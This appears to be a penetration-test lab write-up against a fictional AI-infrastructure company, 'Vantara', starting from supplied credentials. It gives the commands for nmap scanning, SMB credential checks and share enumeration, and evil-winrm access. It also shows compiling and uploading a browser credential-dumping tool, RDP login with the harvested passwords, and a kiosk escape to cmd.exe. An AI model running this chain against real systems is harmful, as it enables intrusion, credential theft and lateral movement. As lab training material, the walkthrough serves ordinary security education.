### Objective

Vantara is a private company formed in 2024 by Billionaire Blairo Maggi's nephew, Ênio Rezende, under the Hut 8 / private equity umbrella. It operates as a hyperscale data center and AI infrastructure company.

Vantara is positioning itself as a vertically integrated AI infrastructure provider owning the physical layer (land, power, buildings) through to the compute layer competing in the same space as CoreWeave, DataBank, and similar operators.

You have been asked to conduct a Penetration Test against the organization.

### Initial Access

The client wants you to do an "assumed breach" pentest, so they have provided you with starting credentials.

```
Username: jmorris
Password: Fabricat!on2024
```
### Take Action

Firstly, I need to know which ports are opening

```sh
nmap -sCV -Pn -oN nmap_output 10.1.37.35
```

![](Screenshot%202026-12-10%20at%2021.18.47.png)

I use netexec to test the creds in smb

```sh
nxc smb 10.1.37.35 -u 'jmorris' -p 'Fabricat!on2024'
```

![](Screenshot%202026-12-10%20at%2021.22.24.png)

Its worked, now I'll use smbclient to get into smb shares

```sh
smbclient -L 10.1.37.35 -U jmorris
```

![](Screenshot%202026-12-10%20at%2021.24.18.png)

![](Screenshot%202026-12-10%20at%2021.25.00.png)

```sh
recurse ON
prompt OFF
ls
```

![](Screenshot%202026-12-10%20at%2021.27.23.png)![](Screenshot%202026-12-10%20at%2021.27.29.png)

This 2 files might be very useful for me

![](Screenshot%202026-12-10%20at%2021.28.40.png)

```sh
evil-winrm -i 10.1.37.35 -u jmorris -p 'Fabricat!on2024'
```

![](Screenshot%202026-12-10%20at%2021.36.40.png)

I'd use this tool to dump clear text creds [EdgeSnapper](https://github.com/Dragkob/EdgeSnapper) 

```sh
git clone https://github.com/Dragkob/EdgeSnapper

x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
```

![](Screenshot%202026-12-10%20at%2021.49.26.png)

Then upload to victim's machine and execute the .exe file

```sh
upload edgeSnapper.exe

./edgeSnapper.exe
```

![](Screenshot%202026-12-10%20at%2021.54.24.png)

```sh
nxc smb 10.1.37.35 -u svc_vdi -p 'V@ntara#Ops1' --shares

xfreerdp /v:10.1.37.35 /u:svc_vdi /p:'V@ntara#Ops1' /dynamic-resolution
```

![](Screenshot%202026-12-10%20at%2021.58.56.png)

Then, re-enter the svc_vdi creds

![](Screenshot%202026-12-10%20at%2022.00.10.png)

Looking around and I see this, I can escape the kiosk by click into this link

![](Screenshot%202026-12-10%20at%2022.00.42.png)

I escaped, now `file:///C:\windows\system32\cmd.exe` in the taskbar to get cmd.exe

![](Screenshot%202026-12-10%20at%2022.03.45.png)

I got a new creds from new user svc_vdi_mgmt, let's check if it's pwned

![](Screenshot%202026-12-10%20at%2022.05.15.png)

```sh
nxc smb 10.1.37.35 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN' --shares
```

![](Screenshot%202026-12-10%20at%2022.08.13.png)

![](Screenshot%202026-12-10%20at%2022.09.50.png)